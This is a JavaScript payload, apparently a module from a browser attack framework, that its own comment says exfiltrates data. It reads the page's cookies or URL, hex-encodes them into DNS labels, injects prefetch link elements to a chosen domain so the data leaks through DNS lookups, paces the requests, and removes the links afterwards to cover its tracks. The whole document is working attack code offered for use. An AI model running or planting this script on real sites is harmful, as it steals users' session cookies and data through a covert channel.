// Exfiltrate data encoded in DNS prefetch link elements
(async function(args, report) {
  var _root = document.body || document.documentElement;
  function _el(t) { try { return document.createElementNS('http://www.w3.org/1999/xhtml', t); } catch(e) { return document.createElement(t); } }

  var data = (args && args.data) || (document.cookie || window.location.href);
  var domain = (args && args.domain) || (window.location.hostname || 'exfil.local');
  var delay = (args && args.delay) || 50;

  function toHex(str) {
    var hex = '';
    for (var i = 0; i < str.length; i++) {
      var code = str.charCodeAt(i);
      hex += code.toString(16).padStart(2, '0');
    }
    return hex;
  }

  var encoded = toHex(data);

  var maxLabelLen = 63;
  var maxLabelsPerQuery = 3;
  var labels = [];
  for (var i = 0; i < encoded.length; i += maxLabelLen) {
    labels.push(encoded.substring(i, i + maxLabelLen));
  }

  var chunks = [];
  var chunkLabels = [];
  for (var j = 0; j < labels.length; j++) {
    chunkLabels.push(labels[j]);
    if (chunkLabels.length >= maxLabelsPerQuery || j === labels.length - 1) {
      var hostname = chunkLabels.join('.') + '.' + domain;
      if (hostname.length <= 253) {
        chunks.push(hostname);
      } else {
        chunks.push(chunkLabels.slice(0, -1).join('.') + '.' + domain);
        chunkLabels = [chunkLabels[chunkLabels.length - 1]];
        if (j === labels.length - 1) {
          chunks.push(chunkLabels.join('.') + '.' + domain);
        }
      }
      if (hostname.length <= 253) {
        chunkLabels = [];
      }
    }
  }

  var totalChunks = chunks.length;
  var sentCount = 0;

  for (var k = 0; k < chunks.length; k++) {
    var seqPrefix = k.toString(16).padStart(2, '0') + 'a' + '.';
    var fullHostname = seqPrefix + chunks[k];

    if (fullHostname.length > 253) {
      var overflow = fullHostname.length - 253;
      var parts = chunks[k].split('.');
      while (overflow > 0 && parts.length > 2) {
        var removed = parts.splice(parts.length - 2, 1)[0];
        overflow -= (removed.length + 1);
      }
      fullHostname = seqPrefix + parts.join('.');
    }

    var link = _el('link');
    link.rel = 'prefetch';
    link.href = '//' + fullHostname;
    (document.head || document.documentElement).appendChild(link);
    sentCount++;

    if (delay > 0 && k < chunks.length - 1) {
      await new Promise(function(resolve) { setTimeout(resolve, delay); });
    }
  }

  var cleanup = document.querySelectorAll('link[rel="prefetch"][href*=".' + domain + '"]');
  setTimeout(function() {
    for (var m = 0; m < cleanup.length; m++) {
      try { cleanup[m].parentNode.removeChild(cleanup[m]); } catch(e) {}
    }
  }, 5000);

  return {
    success: true,
    chunks_sent: sentCount,
    total_chunks: totalChunks,
    data_length: data.length,
    encoded_length: encoded.length,
    domain: domain,
    timestamp: Date.now()
  };
})
